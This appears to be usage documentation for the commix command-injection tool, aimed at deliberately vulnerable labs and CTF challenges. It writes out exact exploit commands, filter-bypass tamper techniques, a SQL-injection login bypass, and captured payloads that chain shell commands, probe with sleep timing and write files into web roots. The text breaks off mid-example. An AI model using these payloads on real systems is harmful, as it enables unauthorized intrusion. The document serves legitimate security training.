Commix offers comprehensive support for command injection exploitation across a wide range of backend technologies and web application environments. Its flexible payload generation and injection techniques enable it to target diverse server-side languages and frameworks, including but not limited to the most commonly used ones. 

This broad compatibility allows penetration testers and security researchers to assess and exploit command injection vulnerabilities in applications developed with various programming languages and platforms, ensuring thorough and effective testing coverage.
- PHP - Classic and advanced injection scenarios in PHP applications, including cookie, header, and POST parameters.
- Python - Injection in Python-powered web services, including Flask, Django, and custom APIs.
- Perl - CGI and other Perl-based web services vulnerable to command injection.
- Ruby - Exploitation of Ruby web apps or services with injection points.
- CGI - Classic Common Gateway Interface scripts (any language) vulnerable to shell injection.
- GCH - Generic command handler-based injection points.
- ASP.NET _([Experimental](https://gist.github.com/stasinopoulos/95ce3d164fec1d477f80ea3675be2021))_ - Emerging support for command injection in ASP.NET applications.
- JSP _([Experimental](https://gist.github.com/stasinopoulos/95861570bdd6c9ab70325cc9ca68afd3))_ - Experimental handling of Java Server Pages environments.

This document presents a curated collection of commix usage examples targeting various intentionally vulnerable applications. 

> [!NOTE]
> The outputs below are captures from the build that was current when each example was written. The
> number of HTTP(S) requests, the payload tokens and the paths a payload writes to change between
> builds and between installations of the same target, so a run of the same command today can report
> a different total with the same findings.

| #  | Target application                                   | Description                                                                                       |
|----|----------------------------------------------------|-------------------------------------------------------------------------------------------------|
| 1  | [Damn Vulnerable Web Application (DVWA)](http://www.dvwa.co.uk/)  | A deliberately vulnerable PHP/MySQL web app designed to practice and test common web vulnerabilities, including command injection at various security levels. |
| 2  | [php-Charts 1.0](http://www.exploit-db.com/exploits/25496/)       | An open-source PHP charting tool with a known command injection vulnerability via GET parameters that can be exploited with custom payload encapsulation. |
| 3  | [OWASP Mutillidae](https://www.owasp.org/index.php/Category:OWASP_Mutillidae) | A free, open-source, deliberately vulnerable web app providing a wide range of vulnerabilities for learning purposes, including injection via POST parameters with customizable headers and proxy support. |
| 4  | [Persistence](https://www.vulnhub.com/entry/persistence-1,103/)   | A vulnerable web application designed to demonstrate advanced command injection exploitation using alternative shell environments like Python. |
| 5  | [Damn Vulnerable NodeJS Application](https://github.com/appsecco/dvna) | A Node.js-based vulnerable app used for learning, containing command injection flaws through POST parameters passed unsafely to system commands. |
| 6  | [Kioptrix Level 1.1 (#2)](http://www.kioptrix.com/dlvm/Kioptrix_Level_2.rar) | A vulnerable Linux virtual machine used for penetration testing practice, with command injection in authenticated POST requests. |
| 7  | [Kioptrix 2014 (#5)](https://www.vulnhub.com/entry/kioptrix-2014-5,62/) | Another Kioptrix VM variant featuring command injection vulnerabilities exploitable through GET requests with header manipulation. |
| 8  | [CVE-2014-6271 / Shellshock](https://pentesterlab.com/exercises/cve-2014-6271) | A vulnerability affecting Bash shell that allows remote command execution via environment variables; exploitable on vulnerable CGI scripts and HTTP headers. |
| 9  | [commix-testbed (cookie)](https://github.com/commixproject/commix-testbed/blob/master/scenarios/cookie/cookie(classic).php) | A controlled test environment provided by commix for experimenting with cookie-based command injection techniques. |
| 10 | [commix-testbed (user-agent)](https://github.com/commixproject/commix-testbed/blob/master/scenarios/user-agent/ua(classic).php) | Part of the commix testbed simulating injection via the User-Agent HTTP header to demonstrate header-based command injection. |
| 11 | [commix-testbed (referer)](https://github.com/commixproject/commix-testbed/blob/master/scenarios/referer/referer(classic).php) | Commix testbed scenario demonstrating command injection through the Referer HTTP header.       |
| 12 | [Flick 2](https://www.vulnhub.com/entry/flick-2,122/)             | A vulnerable web application featuring injection points in custom HTTP headers, often used for testing Base64-encoded payloads and token authentication bypasses. |
| 13 | [commix-testbed (JSON-based)](https://github.com/commixproject/commix-testbed/blob/master/scenarios/regular/POST/classic_json.php) | Commix testbed environment supporting testing of command injection in JSON-formatted HTTP request bodies. |
| 14 | [Damn Vulnerable GraphQL Application](https://github.com/dolevf/Damn-Vulnerable-GraphQL-Application) | A deliberately vulnerable GraphQL API showcasing injection flaws in both mutations and queries, useful for security testing of modern API frameworks. |
| 15 | [commix-testbed (XML-based)](https://github.com/commixproject/commix-testbed/blob/master/scenarios/regular/POST/classic_xml.php) | Test environment designed to demonstrate command injection in XML payloads submitted via HTTP requests. |
| 16 | [Damn Vulnerable Web Sockets](https://github.com/interference-security/DVWS) | A vulnerable web application demonstrating command injection in services accessible only through WebSocket proxies, extending testing capabilities to real-time communication protocols. |
| 17 | [**YesWeHack Dojo #30: Terminal Isolation**](https://dojo-yeswehack.com/challenge-of-the-month/Dojo-30) | A `sprintf`/`escapeshellarg` logic flaw lets `$(...)` command substitution survive inside a re-quoted `echo`, gated by a filter blocking quotes/backticks/braces and requiring the whole argument stay whitespace-free. |
| 18 | [**YesWeHack Dojo #36: Shell Escape**](https://www.yeswehack.com/dojo/dojo-ctf-challenge-winners-36) | Chained broken access control (SQL `LIKE` wildcard bypass) and OS command injection, gated by a filter blocking every letter plus `_*^@%+=:,./-`.|
| 19 | [**YesWeHack Dojo #41: Ruby Treasure**](https://www.yeswehack.com/dojo/dojo-ctf-challenge-winners-41) | A filename filter matches `^[a-zA-Z0-9_-]+$` per line rather than across the whole string, so one clean line anywhere in a multi-line value is enough; Ruby's `IO.read` runs the rest as a shell command when the value starts with `\|`. |
| 20 | [**YesWeHack Dojo #46: Ghost Whisper**](https://www.yeswehack.com/dojo/dojo-challenge-solution-46) | A `str.replace("'", "_")` filter runs before `unicodedata.normalize("NFKC", ...)`, so a fullwidth apostrophe survives the replace and is folded back into a real `'` afterwards, closing a quote the app wraps the value in. |
| 21 | [commix-testbed (out-of-band)](https://github.com/commixproject/commix-testbed/blob/master/scenarios/regular/POST/blind.php) | Commix testbed scenario proving execution over an out-of-band (interactsh) channel, for a target whose response never confirms it and never delays. |
| 22 | [**Root-Me: Command injection - Filter bypass**](https://www.root-me.org/en/Challenges/Web-Server/Command-injection-Filter-bypass) | A blacklist strips `\ $ \| \` ; & < > ]` outright, leaving neither of POSIX shell's two command-substitution syntaxes standing - only a bare newline still separates commands. |

Each example includes:
- A short explanation of the technique or scenario.
- The vulnerable target endpoint or parameter.
- The exact command used to exploit the vulnerability.

Every run that finds something ends the same way: the injection point(s), and then what the target
was worked out to be - the technology the response headers named and the shell that ran the payload.
Both were settled by requests the detection had to send anyway, so none of it costs a request, and
a line whose answer was never learned is left out rather than guessed at (the operating system is
not part of this summary - it is only reported when `--current-user`, `--hostname`, `--sys-info` or
similar asks the target for it by name):

**PoC:**
```text
[14:59:15] [info] Fetching the target environment.
Web application technology: 'Apache 2.4.7, PHP 5.5.9'
Command shell type: 'POSIX'
```

Nothing is enumerated on its own: `--current-user`, `--hostname`, `--sys-info` and the rest run
only when they are asked for.

## Contents

- [1. Damn Vulnerable Web Application](#1-damn-vulnerable-web-application)
- [2. php-Charts 1.0](#2-php-charts-10)
- [3. OWASP Mutillidae](#3-owasp-mutillidae)
- [4. Persistence](#4-persistence)
- [5. Damn Vulnerable NodeJS Application](#5-damn-vulnerable-nodejs-application)
- [6. Kioptrix: Level 1.1 (#2)](#6-kioptrix-level-11-2)
- [7. Kioptrix: 2014 (#5)](#7-kioptrix-2014-5)
- [8. CVE-2014-6271/Shellshock](#8-cve-2014-6271shellshock)
- [9. commix-testbed (cookie)](#9-commix-testbed-cookie)
- [10. Example against commix-testbed (user-agent)](#10-example-against-commix-testbed-user-agent)
- [11. commix-testbed (referer)](#11-commix-testbed-referer)
- [12. Flick 2](#12-flick-2)
- [13. commix-testbed (JSON-based)](#13-commix-testbed-json-based)
- [14. Damn Vulnerable GraphQL Application](#14-damn-vulnerable-graphql-application)
- [15. commix-testbed (XML-based)](#15-commix-testbed-xml-based)
- [16. Damn Vulnerable Web Sockets](#16-damn-vulnerable-web-sockets)
- [17. YesWeHack Dojo #30: Terminal Isolation](#17-yeswehack-dojo-30-terminal-isolation)
- [18. YesWeHack Dojo #36: Shell Escape](#18-yeswehack-dojo-36-shell-escape)
- [19. YesWeHack Dojo #41: Ruby Treasure](#19-yeswehack-dojo-41-ruby-treasure)
- [20. YesWeHack Dojo #46: Ghost Whisper](#20-yeswehack-dojo-46-ghost-whisper)
- [21. commix-testbed (out-of-band)](#21-commix-testbed-out-of-band)
- [22. Root-Me: Command injection - Filter bypass](#22-root-me-command-injection---filter-bypass)


---

#### 1. [Damn Vulnerable Web Application](http://www.dvwa.co.uk/)

Command injection in `vulnerabilities/exec/`, through the `ip` parameter of the *Ping a device*
form. The security level travels in the `security` cookie, next to the `PHPSESSID` of a logged-in
session, so one command line serves every level - what changes is how much of the payload survives
the application's filtering, and therefore which technique gets to prove the injection.

The runs below walk the levels in order. `--flush-session` is in each of them because the finding
from the previous level would otherwise be resumed from the session file instead of tested again.

**Low security**: nothing is filtered. `;`, `&&` and `|` all chain a command of your own, so the
parameter answers to every technique:

```bash
python commix.py --url="http://dvwa/vulnerabilities/exec/" \
--data="ip=127.0.0.1&Submit=Submit" \
--flush-session \
--cookie="security=low; PHPSESSID=nq30op434117mo7o2oe5bl7is4"
```

```
Identified the following injection point(s) with a total of 63 HTTP(S) requests:
Parameter: ip (POST)
 * Technique: Results-based
 * Type: Classic command injection
 * Payload: 127.0.0.1;echo ENKIAB$((71+51))$(echo ENKIAB)ENKIAB;

 * Technique: Boolean-based
 * Type: Blind command injection
 * Payload: 127.0.0.1;JVIR=$(echo RBZHGX);if [ ${#JVIR} -eq 6 ];then echo LRBUBN;fi;

 * Technique: Time-based
 * Type: Blind command injection
 * Payload: 127.0.0.1;JVIR=$(echo YNUHNR);JVIR1=${#JVIR};sleep $((5*(6==$JVIR1)));

 * Technique: File-based
 * Type: Blind command injection
 * Payload: 127.0.0.1;echo BCYBIS >/var/www/html/BCYBIS.txt;
[23:12:18] [info] Fetching the target environment.
Web application technology: 'Apache 2.4.25'
Command shell type: 'POSIX'
[23:12:18] [info] Executing operating system command: 'id'.
Execution output: 'uid=33(www-data) gid=33(www-data) groups=33(www-data)'
[23:12:18] [info] Cleaning up the file ('BCYBIS.txt') used for command execution.
[23:12:18] [info] Re-run with the '--os-shell' switch to access a command shell.
```

**Medium security**: `;` and `&&` are removed from the parameter before it reaches the shell. A
single `&` is not, so the classic technique carries on with that separator, while the two that
follow it fall back to `|`:

```bash
python commix.py --url="http://dvwa/vulnerabilities/exec/" \
--data="ip=127.0.0.1&Submit=Submit" \
--flush-session \
--cookie="security=medium; PHPSESSID=nq30op434117mo7o2oe5bl7is4"
```

```
Identified the following injection point(s) with a total of 68 HTTP(S) requests:
Parameter: ip (POST)
 * Technique: Results-based
 * Type: Classic command injection
 * Payload: 127.0.0.1&echo STMCMV$((29+26))$(echo STMCMV)STMCMV&

 * Technique: Boolean-based
 * Type: Blind command injection
 * Payload: 127.0.0.1\nHPFG=$(echo HDIQHT)\nif [ ${#HPFG} -eq 6 ]\nthen echo UNPHZO\nfi\n

 * Technique: Time-based
 * Type: Blind command injection
 * Payload: 127.0.0.1\nHPFG=$(echo XYODIQ)\nHPFG1=${#HPFG}\nsleep $((5*(6==$HPFG1)))\n

 * Technique: File-based
 * Type: Blind command injection
 * Payload: 127.0.0.1\necho CLXSYI >/var/www/html/CLXSYI.txt\n
[23:13:09] [info] Fetching the target environment.
Web application technology: 'Apache 2.4.25'
Command shell type: 'POSIX'
[23:13:09] [info] Executing operating system command: 'id'.
Execution output: 'uid=33(www-data) gid=33(www-data) groups=33(www-data)'
[23:13:09] [info] Cleaning up the file ('CLXSYI.txt') used for command execution.
[23:13:09] [info] Re-run with the '--os-shell' switch to access a command shell.
```

**High security**: the blacklist now takes `&`, `;`, `||`, `` ` ``, `-`, `$`, `(`, `)` and `|`
*followed by a space*. A bare `|` still chains, but a payload that reads its own output back cannot
be written without `$(` and `)`, so the classic and time-based ones are filtered down to something
the shell no longer executes - the heuristic test says as much before either is tried. What survives
the blacklist is `echo`, a redirect and a path, which is exactly the file-based payload, and the
same command line falls through to it on its own. The only answer it needs is the writable
directory, offered as `/var/www/html/` already:

```bash
python commix.py --url="http://dvwa/vulnerabilities/exec/" \
--data="ip=127.0.0.1&Submit=Submit" \
--flush-session \
--cookie="security=high; PHPSESSID=nq30op434117mo7o2oe5bl7is4"
```

```
[23:13:56] [warning] Heuristic (basic) test shows that POST parameter 'ip' might not be injectable.
[23:13:57] [info] Attempting to create a file in directory '/var/www/html/' for execution output.
POST parameter 'ip' is vulnerable. Do you want to keep testing the others (if any)? [y/N] N
Identified the following injection point(s) with a total of 117 HTTP(S) requests:
Parameter: ip (POST)
 * Technique: File-based
 * Type: Blind command injection
 * Payload: 127.0.0.1\necho CNDBTF >/var/www/html/CNDBTF.txt\n
[23:13:57] [info] Fetching the target environment.
Web application technology: 'Apache 2.4.25'
Command shell type: 'POSIX'
[23:13:57] [info] Executing operating system command: 'id'.
Execution output: 'uid=33(www-data) gid=33(www-data) groups=33(www-data)'
[23:13:57] [info] Cleaning up the file ('CNDBTF.txt') used for command execution.
[23:13:57] [info] Re-run with the '--os-shell' switch to access a command shell.
```

Naming the technique that works (`--technique=f`) and the directory it writes into
(`--web-root="/var/www/html/"`) finds the same thing for fewer requests - 49 instead of 117 - by not
spending any on the two techniques this level defeats.

---

#### 2. [php-Charts 1.0](http://www.exploit-db.com/exploits/25496/)

`GET`-based parameter injection with custom `prefix` / `suffix`. This example demonstrates injection via a vulnerable `type` parameter using custom payload encapsulation to bypass basic filtering.

```bash  
python commix.py --url="http://192.168.178.55/php-charts_v1.0/wizard/index.php?type=test" \
--prefix="'" \
--suffix="//"
```

---

#### 3. [OWASP Mutillidae](https://www.owasp.org/index.php/Category:OWASP_Mutillidae)

`POST` parameter in DNS lookup feature, with custom headers and proxy. This example uses commix to inject via `target_host` while supplying additional headers and routing traffic through a proxy (e.g., `Burp Suite`).

```bash  
python commix.py --url="http://192.168.178.46/mutillidae/index.php?popUpNotificationCode=SL5&page=dns-lookup.php" \
--data="target_host=127.0.0.1" \
--headers="Accept-Language:fr\nETag:123\n" \
--proxy="127.0.0.1:8081"
```

---

#### 4. [Persistence](https://www.vulnhub.com/entry/persistence-1,103/)

Command injection in `debug.php`, using an alternative interpreter. Commix can build its payloads with an alternative interpreter for stable exploitation; here, `Python` is used for environments where `bash` or `sh` are not suitable.

```bash  
python commix.py --url="http://192.168.178.8/debug.php" \
--data="addr=127.0.0.1" \
--interpreter="Python"
```

---

#### 5. [Damn Vulnerable NodeJS Application](https://github.com/appsecco/dvna)

Command injection in address parameter via `NodeJS` endpoint. This `POST`-based injection targets `Node.js` backends that may pass input directly to shell commands.

```bash  
python commix.py --url="http://127.0.0.1:9090/app/ping" \
--data "address=127.0.0.1" \
--cookie="connect.sid=s%3AIdvte5ieuGQC5C8jt5aSyUTSF8xZtls8.3fwCVsyypx%2BLGXtiF1JTBrqbmjp%2B29vwKoL0uxcHub8"
```

---

#### 6. [Kioptrix: Level 1.1 (#2)](http://www.kioptrix.com/dlvm/Kioptrix_Level_2.rar)

`POST` injection after authentication bypass. This command demonstrates how commix can handle session-based injections, including logging in via `--auth-url` before attacking.

```bash  
python commix.py --url="http://192.168.178.2/pingit.php" \
--data="ip=127.0.0.1E&submit=submit" \
--auth-url="http://192.168.178.2/index.php" \
--auth-data="uname=admin&psw=%27+OR+1%3D1--+-&btnLogin=Login"
```

---

#### 7. [Kioptrix: 2014 (#5)](https://www.vulnhub.com/entry/kioptrix-2014-5,62/)

`GET` injection with custom `User-Agent` and specific technique. This command uses a forged `User-Agent` header and a specific technique (`--technique="f"`) against `drawimage.php`.

```bash  
python commix.py --url="http://192.168.178.6:8080/phptax/drawimage.php?pfilez=127.0.0.1&pdf=make" \
--user-agent="Mozilla/4.0 Mozilla4_browser" \
--technique="f" \
--web-root="/"
```

---

#### 8. [CVE-2014-6271/Shellshock](https://pentesterlab.com/exercises/cve-2014-6271):

Shellshock-vulnerable CGI endpoint

Commix can directly exploit `Bash` environment variable injection vulnerabilities (commonly known as `Shellshock`) using the `--module=shellshock` option. This allows detection and exploitation of affected targets by injecting payloads through vulnerable HTTP headers or parameters that influence Bash environment variables.

```bash  
python commix.py --url="http://192.168.178.4/cgi-bin/status/" --module=shellshock
```

---

#### 9. [commix-testbed (cookie)](https://github.com/commixproject/commix-testbed/blob/master/scenarios/cookie/cookie(classic).php)

Commix supports exploiting command injection vulnerabilities through `Cookie` parameters. This example focuses on the `addr` cookie value for injection.

```bash  
python commix.py --url="http://commix-testbed/scenarios/cookie/cookie(classic).php" \
--level=2 \
--cookie="addr=127.0.0.1"
```

**PoC:** The `addr` cookie is the injection point; adding
`--os-cmd="id"` to the command above confirms exploitation. Left unrestricted, commix confirms the
parameter is injectable via all four techniques:

```text
Identified the following injection point(s) with a total of 53 HTTP(S) requests:
Parameter: addr (Cookie)
 * Technique: Results-based
 * Type: Classic command injection
 * Payload: 127.0.0.1;echo DNNYBR$((43+26))$(echo DNNYBR)DNNYBR;

 * Technique: Boolean-based
 * Type: Blind command injection
 * Payload: 127.0.0.1;NLZG=$(echo XIRYAB);[ ${#NLZG} -eq 6 ];

 * Technique: Time-based
 * Type: Blind command injection
 * Payload: 127.0.0.1;NLZG=$(echo QEWTAJ);NLZG1=${#NLZG};sleep $((5*(6==$NLZG1)));

 * Technique: File-based
 * Type: Blind command injection
 * Payload: 127.0.0.1;echo YJUPNQ >/var/www/html/YJUPNQ.txt;
```

---

#### 10. Example against [commix-testbed (user-agent)](https://github.com/commixproject/commix-testbed/blob/master/scenarios/user-agent/ua(classic).php)

This example demonstrates exploiting a classic injection vulnerability in the `User-Agent` header by specifying the injection point with the `-p user-agent` flag. The `--level=3` option increases the number of tests and payloads to improve detection accuracy.

```bash  
python commix.py --url="http://commix-testbed/scenarios/user-agent/ua(classic).php" \
--level=3 \
-p user-agent
```

**PoC:** The `User-Agent` header is the injection point;
adding `--os-cmd="id"` to the command above confirms exploitation. Left unrestricted, commix confirms
the parameter is injectable via all four techniques:

```text
Identified the following injection point(s) with a total of 162 HTTP(S) requests:
Parameter: user-agent (HTTP Header)
 * Technique: Results-based
 * Type: Classic command injection
 * Payload: commix/v4.2.dev179 (https://commixproject.com)';echo DXIGYO$((1+80))$(echo DXIGYO)DXIGYO;'

 * Technique: Boolean-based
 * Type: Blind command injection
 * Payload: commix/v4.2.dev179 (https://commixproject.com)'\nMNRV=$(echo WKLLRO)\n[ ${#MNRV} -eq 6 ]\n'

 * Technique: Time-based
 * Type: Blind command injection
 * Payload: commix/v4.2.dev179 (https://commixproject.com)';MNRV=$(echo BJITZX);MNRV1=${#MNRV};sleep $((5*(6==$MNRV1)));'

 * Technique: File-based
 * Type: Blind command injection
 * Payload: commix/v4.2.dev179 (https://commixproject.com)';echo TZRSNQ >/var/www/commix-testbed.com/public_html/TZRSNQ.txt;'
[23:05:50] [info] Fetching the target environment.
Web application technology: 'Apache 2.4.7, PHP 5.5.9'
Command shell type: 'POSIX'
[23:05:50] [info] Executing operating system command: 'id'.
Execution output: 'uid=33(www-data) gid=33(www-data) groups=33(www-data)'
```

---

#### 11. [commix-testbed (referer)](https://github.com/commixproject/commix-testbed/blob/master/scenarios/referer/referer(classic).php)

This example demonstrates exploiting a classic injection vulnerability in the `Referer` header by specifying the injection point with the `-p referer` flag. The `--level=3` option increases the number of tests and payloads to improve detection accuracy.

```bash  
python commix.py --url="http://commix-testbed/scenarios/referer/referer(classic).php" \
--level=3 \
-p referer
```

**PoC:** The `Referer` header is the injection point;
adding `--os-cmd="id"` to the command above confirms exploitation. Left unrestricted, commix confirms
the parameter is injectable via all four techniques:

```text
Identified the following injection point(s) with a total of 162 HTTP(S) requests:
Parameter: referer (HTTP Header)
 * Technique: Results-based
 * Type: Classic command injection
 * Payload: http://localhost:8081/scenarios/referer/referer(classic).php';echo KAQPNZ$((22+41))$(echo KAQPNZ)KAQPNZ;'

 * Technique: Boolean-based
 * Type: Blind command injection
 * Payload: http://localhost:8081/scenarios/referer/referer(classic).php'\nJLRQ=$(echo IOKNTG)\n[ ${#JLRQ} -eq 6 ]\n'

 * Technique: Time-based
 * Type: Blind command injection
 * Payload: http://localhost:8081/scenarios/referer/referer(classic).php';JLRQ=$(echo XWBMRT);JLRQ1=${#JLRQ};sleep $((5*(6==$JLRQ1)));'

 * Technique: File-based
 * Type: Blind command injection
 * Payload: http://localhost:8081/scenarios/referer/referer(classic).php';echo IRMRRS >/var/www/commix-testbed.com/public_html/IRMRRS.txt;'
[23:06:29] [info] Fetching the target environment.
Web application technology: 'Apache 2.4.7, PHP 5.5.9'
Command shell type: 'POSIX'
[23:06:29] [info] Executing operating system command: 'id'.
Execution output: 'uid=33(www-data) gid=33(www-data) groups=33(www-data)'
```

---

#### 12. [Flick 2](https://www.vulnhub.com/entry/flick-2,122/)

Commix supports injecting payloads into custom HTTP headers, including authentication headers, with optional `Base64` encoding. This is especially useful when testing APIs or services that require token-based authentication and expect `Base64`-encoded data in headers.

```bash  
python commix.py --url="https://192.168.2.12/do/cmd/*" \
--headers="X-UUID:commix\nX-Token:dTGzPdMJlOoR3CqZJy7oX9JU72pvwNEF" \
--param-encoding=base64
```

---

#### 13. [commix-testbed (JSON-based)](https://github.com/commixproject/commix-testbed/blob/master/scenarios/regular/POST/classic_json.php):

Commix automatically detects `JSON` content in the request body and targets specified fields for injection. In this example, the `addr` field within the `JSON` payload is modified to exploit command injection vulnerabilities.

The member's own value stays in front of the payload, as it does for a form field. A member the application validates or echoes back is therefore tested as it would be through a form.

```bash  
python commix.py --url="http://commix-testbed/scenarios/regular/POST/classic_json.php" \
--data='{"addr":"127.0.0.1","name":"ancst"}'
```

**PoC:** The JSON body's `addr` field is the injection
point; adding `--os-cmd="id"` to the command above confirms exploitation. Left unrestricted, commix
confirms the parameter is injectable via all four techniques:

```text
Identified the following injection point(s) with a total of 55 HTTP(S) requests:
Parameter: addr (POST)
 * Technique: Results-based
 * Type: Classic command injection
 * Payload: ;echo QOKEVQ$((80+62))$(echo QOKEVQ)QOKEVQ;

 * Technique: Boolean-based
 * Type: Blind command injection
 * Payload: ;HKOK=$(echo REDWPX);[ ${#HKOK} -eq 6 ];

 * Technique: Time-based
 * Type: Blind command injection
 * Payload: ;HKOK=$(echo RRFAHH);HKOK1=${#HKOK};sleep $((5*(6==$HKOK1)));

 * Technique: File-based
 * Type: Blind command injection
 * Payload: ;echo IENAIP >/var/www/commix-testbed.com/public_html/IENAIP.txt;
[23:07:14] [info] Fetching the target environment.
Web application technology: 'Apache 2.4.7, PHP 5.5.9'
Command shell type: 'POSIX'
[23:07:14] [info] Executing operating system command: 'id'.
Execution output: 'uid=33(www-data) gid=33(www-data) groups=33(www-data)'
```

---

#### 14. [Damn Vulnerable GraphQL Application](https://github.com/dolevf/Damn-Vulnerable-GraphQL-Application)

Commix supports detecting and exploiting command injection vulnerabilities within `GraphQL` mutations and queries by injecting payloads into parameters embedded in the `GraphQL` request body.

In following both cases, commix parses the `JSON` payload and injects malicious commands into the specified `GraphQL` parameters to test and exploit command injection flaws.

1. `ImportPaste` Mutation Injection:
Example of exploiting injection via a GraphQL mutation.

```bash  
python commix.py --url="http://127.0.0.1:5000/graphql" \
--data='{"query":"mutation{importPaste(host:\"commixproject.com\" , port:80 , path:\"/\" , scheme:\"http\"){result}}"}'
```

2. `systemDiagnostics` Query Injection:
Example of targeting a vulnerable GraphQL query, injecting into the `cmd` parameter.

```bash  
python commix.py --url="http://127.0.0.1:5000/graphql" \
--data='{"query":"query {systemDiagnostics(username:\"admin\" , password:\"admin123\" , cmd:\"test\")}"}' \
-p cmd
```

---

#### 15. [commix-testbed (XML-based)](https://github.com/commixproject/commix-testbed/blob/master/scenarios/regular/POST/classic_xml.php)

Commix supports injecting payloads into `XML` data sent in the request body. This example targets the `addr` element within the `XML` structure, which is vulnerable to command injection.

```bash  
python commix.py --url="http://commix-testbed/scenarios/regular/POST/classic_xml.php" \
--data='<?xml version="1.0" encoding="UTF-8"?><ping><addr>127.0.0.1</addr><count>4</count></ping>'
```

**PoC:** The `<addr>` element is the injection point;
adding `--os-cmd="id"` to the command above confirms exploitation. Left unrestricted, commix confirms
the parameter is injectable via all four techniques:

```text
Identified the following injection point(s) with a total of 63 HTTP(S) requests:
Parameter: addr (POST)
 * Technique: Results-based
 * Type: Classic command injection
 * Payload: 127.0.0.1;echo UPEHBS$((43+28))$(echo UPEHBS)UPEHBS;

 * Technique: Boolean-based
 * Type: Blind command injection
 * Payload: 127.0.0.1;VHXI=$(echo DEKHBS);if [ ${#VHXI} -eq 6 ];then echo MFUNZX;fi;

 * Technique: Time-based
 * Type: Blind command injection
 * Payload: 127.0.0.1;VHXI=$(echo RVMKBG);VHXI1=${#VHXI};sleep $((5*(6==$VHXI1)));

 * Technique: File-based
 * Type: Blind command injection
 * Payload: 127.0.0.1;echo HOKDZW >/var/www/commix-testbed.com/public_html/HOKDZW.txt;
[23:07:57] [info] Fetching the target environment.
Web application technology: 'Apache 2.4.7, PHP 5.5.9'
Command shell type: 'POSIX'
[23:07:57] [info] Executing operating system command: 'id'.
Execution output: 'uid=33(www-data) gid=33(www-data) groups=33(www-data)'
```

---

#### 16. [Damn Vulnerable Web Sockets](https://github.com/interference-security/DVWS)

Commix can exploit command injection vulnerabilities in backends accessible only through `WebSocket` proxies. This method enables testing and exploitation in scenarios where direct HTTP access to the backend is unavailable, but traffic is proxied via `WebSocket` connections. By bridging traditional HTTP injection techniques with WebSocket communication, commix broadens the attack surface for modern web applications.

This setup requires an `HTTP-to-WebSocket` proxy that forwards HTTP requests to the `WebSocket` application, facilitating seamless injection testing over `WebSocket` protocols.

1. Run the [HTTP2WebSocket](https://github.com/dawid-czarnecki/HTTP2WebSocket) listener on port `3333` to proxy requests to the `WebSocket` app at `ws://dvws.local:8080`:

```bash  
python HTTP2WebSocket.py -l 3333 -t ws://dvws.local:8080
```

2. Once the HTTP-to-WebSocket proxy is established and listening on the specified port, commix sends its injection payloads to the proxied HTTP endpoint. By modifying parameters such as addr in the POST data, commix leverages the proxy to interact with the WebSocket-connected backend, triggering command injection vulnerabilities.

```bash  
python commix.py --url="http://127.0.0.1:3333/command-execution" \
--data="addr=127.0.0.1"
```

---

#### 17. [YesWeHack Dojo #30: Terminal Isolation](https://dojo-yeswehack.com/challenge-of-the-month/Dojo-30)

A single `output` parameter must read as exactly `"cmd arg"` - the whole raw value is split on
whitespace, and the request is rejected outright unless that produces exactly two pieces. `arg` then
has every `"`, `'`, `` ` ``, `{` and `}` replaced with `_`, before being wrapped in
`escapeshellarg()`. For the `echo` command specifically, the app's own template re-wraps that
already-single-quoted value inside **double** quotes (`sprintf('echo -n "%s"', $arg)`) - single
quotes are inert data inside double quotes, but `$(...)` command substitution still expands there,
so anything shaped like `$(...)` inside `arg` runs for real.

Two things rule out every existing whitespace tamper: `space2ifs` needs the braces in `${IFS}`, which
this filter blocks like any other brace; `ansiquote`/`ansiquoteoctal` need the single quotes in
`$'...'`, which this filter blocks too. `space2ifsraw` replaces a space with `$IFS$9` instead - no
braces, no quotes. `$9` is an empty positional parameter in an ordinary run, so it contributes
nothing beyond cleanly ending the `$IFS` expansion: without it, `$IFS` run straight into a following
letter, digit or underscore would be read as a longer, different (and empty) variable name instead.

```bash
python commix.py --url="http://commix-testbed/scenarios/ctf/dojo30_terminal_isolation.php" \
--data="output=echo%20" --tamper="space2ifsraw" --os-cmd="id"
```

**PoC (verified against [commix-testbed's own recreation](https://github.com/commixproject/commix-testbed/blob/master/scenarios/ctf/dojo30_terminal_isolation.php)
of the challenge's filter, the live Dojo target no longer being reachable for automated testing):**
`--data`'s `echo%20` is the parameter's own value and supplies the one real space the "cmd arg" split
needs: commix places its payload right after that value, and `space2ifsraw` rewrites only the
payload's own spaces (into `$IFS$9`), so the value still splits into exactly `echo` and one argument.
Inside the template's double quotes the separator is plain text - what runs is the `$(...)`
substitution - so the first separator tried already confirms. The default proof-of-execution check
needs nothing extra either: its `+` is not among the characters the filter replaces, and commix sends
it URL-encoded (`%2B`) in the POST body, where it is not read back as a space. Left unrestricted, only
results-based confirms - boolean/time/file-based all need `${...}`, which the same brace block catches:

```text
Identified the following injection point(s) with a total of 96 HTTP(S) requests:
Parameter: output (POST)
 * Technique: Results-based
 * Type: Classic command injection
 * Payload: echo ;printf %s\\40 BZXVCQ$((94+98))$(printf BZXVCQ)BZXVCQ;
[09:51:21] [info] Fetching the target environment.
Web application technology: 'Apache 2.4.7, PHP 5.5.9'
Command shell type: 'POSIX'
[09:51:21] [info] Executing operating system command: 'id'.
Execution output: 'uid=33(www-data) gid=33(www-data) groups=33(www-data)'
```

> [!NOTE]
> See [Command injection testbeds](Command-injection-testbeds) for the original challenge link.

---

#### 18. [YesWeHack Dojo #36: Shell Escape](https://www.yeswehack.com/dojo/dojo-ctf-challenge-winners-36)

A `cmd` parameter is sanitized by a filter that rejects the request outright if it contains **any
letter** (`A-Za-z`) or any of `` _*^@%+=:,./- ``. Digits, `$`, `\`, `'`, whitespace and the common
separators (`;`, `&`, `|`) all pass through untouched.

No existing tamper cleared this: `ansiquote` already hides command names and paths as ANSI-C quoted
strings, but it uses **hex** escapes (`$'\x63\x61\x74'`) - and the `x` in `\x` is itself a letter, so
a filter blocking every letter catches it too. `ansiquoteoctal` does the same rewrite with **octal**
escapes (`$'\143\141\164'`) instead, which spell no letter at all. Combined with the existing
`--skip-calc` switch (which drops the `+` the default proof-of-execution check would otherwise need)
and `printf2echo` (the default `printf` printer writes a `%` this filter also blocks), this clears
the filter with no other technique restriction required - the other three techniques
fail cleanly on their own, since boolean/time/file-based all need `=` or `-` for assignment and test
operators that this filter also blocks.

```bash
python commix.py --url="http://commix-testbed/scenarios/ctf/dojo36_shell_escape.php?cmd=id" \
--tamper="ansiquoteoctal,printf2echo" --skip-calc --os-cmd="id"
```

**PoC (verified against [commix-testbed's own recreation](https://github.com/commixproject/commix-testbed/blob/master/scenarios/ctf/dojo36_shell_escape.php)
